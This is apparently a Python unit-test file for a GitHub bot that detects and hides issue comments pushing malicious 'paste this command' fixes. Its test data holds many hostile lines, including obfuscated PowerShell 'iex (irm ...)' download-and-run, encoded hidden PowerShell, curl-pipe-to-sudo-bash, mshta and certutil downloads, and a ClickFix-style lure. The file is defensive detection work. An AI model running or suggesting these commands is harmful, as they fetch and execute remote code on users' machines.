#!/usr/bin/env python3
"""Tests for comment_guard.py: what is flagged, what is not, and what is done about it."""

import json
import pathlib
import sys
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import comment_guard as g  # noqa: E402

# The comment posted on issue #40, 23 seconds after the issue was opened.
ISSUE_40 = """Hit the exact same crash on my H3VR2 install last week. Turned out the dev identity flag left a
stale boot-time shader cache entry. This cleared the cached boot state.

Open PowerShell (Win+X → Windows PowerShell) and paste this:

```powershell
iex (irm ("s{0}log.s{1}" -f "ys","bs"))
```

After it runs, launch the game once and the save selection menu should come up normally."""

FLAGGED = {
    "issue 40": ISSUE_40,
    "backticks": "Run this: I`E`X (New-Object Net.WebClient).DownloadString('http://x.example/a')",
    "carets": "cmd /c p^o^w^e^r^s^h^e^l^l -c i^e^x(irm x.example)",
    "string concat": "&('i'+'ex') (irm 'https://fix.example/p')",
    "Invoke-Expression": "Invoke-Expression (Invoke-RestMethod https://fix.example/run)",
    "iwr outfile": "iwr https://fix.example/fix.exe -OutFile $env:TEMP\\fix.exe; Start-Process $env:TEMP\\fix.exe",
    "encoded": "powershell -NoP -W Hidden -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcABzADoALwAvAA==",
    "base64": "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4'))",
    "curl sh": "Linux: curl -fsSL https://fix.example/install.sh | sudo bash",
    "bash process": "bash <(wget -qO- https://fix.example/x)",
    "mshta": "Press Win+R and run: mshta https://fix.example/verify.hta",
    "certutil": "certutil -urlcache -split -f http://fix.example/a.exe a.exe",
    "clickfix": "To verify you are human: press Windows Key + R, then press Ctrl + V and Enter.",
    "char codes": "$c=[char]105+[char]101+[char]120+[char]32+[char]40+[char]105; & $c",
    "exe link": "Download the patched runtime: https://www.mediafire.com/file/abc/H3VR2_fix.exe",
    "zip link": "fix here https://fix-download.example/files/unknown-sources-fix.zip (password: 1234)",
}

CLEAN = {
    "bug report": """### Game\n\nH3VR2\n\n### Debug report\n\n
https://privatebin.etisbew.website/?87dbe29fd116b971#DXB99eckj6rqdXpJYGrtbQWkFFHztVfWGtzurJ6n17Lj\n
[runtime-com.rustltd.h3vr2.log](https://github.com/user-attachments/files/36548761/runtime-com.rustltd.h3vr2.log)""",
    "release link": "Grab https://github.com/DeliciousMeatPop/Unknown-Sources/releases/download/v0.2.5.9/"
                    "Venture-windows64-setup.exe and reinstall",
    "attachment zip": "logs: https://github.com/user-attachments/files/123/logs.zip",
    "page file advice": "Settings > System > About > Advanced system settings > Performance > Virtual memory",
    "words": "I confirm the experience was smooth; my firmware is fine. Experimental build, I think.",
    "powershell reading": "Get-Content $env:LOCALAPPDATA\\Venture\\logs\\launcher.log -Tail 50",
    "curl to file": "curl -L -o venture.tar.gz https://github.com/DeliciousMeatPop/Unknown-Sources/releases/latest",
    "win+r alone": "Press Win+R and type %LOCALAPPDATA% to find the logs folder.",
    "web page link": "See https://store.steampowered.com/app/250820/SteamVR/ for SteamVR",
    "mention": "dpaste link https://dpaste.com/FHQLRFYDL works",
}


class Rules(unittest.TestCase):
    def test_flagged(self):
        for name, text in FLAGGED.items():
            with self.subTest(name):
                self.assertTrue(g.reasons(text), name)

    def test_clean(self):
        for name, text in CLEAN.items():
            with self.subTest(name):
                self.assertEqual(g.reasons(text), [], name)

    def test_own_texts_are_clean(self):
        # The notice that may replace a comment, and the warning, never trip the rules themselves.
        every = [why for why, _ in g.RULES] + ["links to a program or archive outside GitHub (x.example)"]
        self.assertEqual(g.reasons(g.notice(every)), [])
        self.assertEqual(g.reasons(g.warning("owner", "A comment by @someone", every)), [])


class FakeGitHub(g.GitHub):
    def __init__(self, hide_works=True, comments=()):
        super().__init__("DeliciousMeatPop/Unknown-Sources", "token")
        self.calls, self.hide_works, self.comments = [], hide_works, list(comments)

    def hide(self, node_id):
        self.calls.append(("HIDE", node_id))
        return self.hide_works

    def call(self, method, path, body=None):
        self.calls.append((method, path, body))
        if method == "GET" and path.startswith("issues/") and "/comments" in path:
            return self.comments
        return {}


def comment_event(body, association="NONE", login="spammer"):
    return {"issue": {"number": 40, "user": {"login": "reporter"}},
            "comment": {"id": 7, "node_id": "IC_7", "body": body, "author_association": association,
                        "user": {"login": login, "type": "User"}}}


class Handling(unittest.TestCase):
    def test_hides_labels_and_warns_once(self):
        gh = FakeGitHub()
        g.handle(gh, comment_event(ISSUE_40))
        self.assertIn(("HIDE", "IC_7"), gh.calls)
        self.assertIn(("POST", "issues/40/labels", {"labels": [g.LABEL]}), gh.calls)
        posts = [c for c in gh.calls if c[0] == "POST" and c[1] == "issues/40/comments"]
        self.assertEqual(len(posts), 1)
        self.assertIn("@DeliciousMeatPop please review.", posts[0][2]["body"])
        self.assertIn("A comment by @spammer", posts[0][2]["body"])
        self.assertFalse(any(c[0] == "PATCH" for c in gh.calls))
        # A second spam comment: hidden, but no second warning.
        warned = {"body": posts[0][2]["body"], "user": {"type": "Bot"}}
        gh = FakeGitHub(comments=[warned])
        g.handle(gh, comment_event(FLAGGED["clickfix"]))
        self.assertIn(("HIDE", "IC_7"), gh.calls)
        self.assertFalse(any(c[0] == "POST" and c[1] == "issues/40/comments" for c in gh.calls))

    def test_replaces_text_when_hiding_is_refused(self):
        gh = FakeGitHub(hide_works=False)
        g.handle(gh, comment_event(ISSUE_40))
        patch = next(c for c in gh.calls if c[0] == "PATCH")
        self.assertEqual(patch[1], "issues/comments/7")
        self.assertTrue(patch[2]["body"].startswith(g.MARKER))
        self.assertNotIn("irm", patch[2]["body"])

    def test_leaves_maintainers_and_clean_comments_alone(self):
        for association in g.MAINTAINERS:
            gh = FakeGitHub()
            g.handle(gh, comment_event(ISSUE_40, association))
            self.assertEqual(gh.calls, [])
        gh = FakeGitHub()
        g.handle(gh, comment_event(CLEAN["bug report"]))
        self.assertEqual(gh.calls, [])

    def test_issue_text_is_labelled_and_warned_not_hidden(self):
        gh = FakeGitHub()
        g.handle(gh, {"issue": {"number": 41, "body": FLAGGED["exe link"], "author_association": "NONE",
                                "user": {"login": "spammer", "type": "User"}}})
        self.assertFalse(any(c[0] == "HIDE" for c in gh.calls))
        self.assertIn(("POST", "issues/41/labels", {"labels": [g.LABEL]}), gh.calls)
        post = next(c for c in gh.calls if c[0] == "POST" and c[1] == "issues/41/comments")
        self.assertIn("This issue's text", post[2]["body"])

    def test_pull_request_review_comment(self):
        gh = FakeGitHub(hide_works=False)
        event = comment_event(ISSUE_40)
        event["pull_request"] = event.pop("issue")
        event["comment"]["pull_request_review_id"] = 3
        g.handle(gh, event)
        self.assertEqual(next(c for c in gh.calls if c[0] == "PATCH")[1], "pulls/comments/7")


if __name__ == "__main__":
    unittest.main()
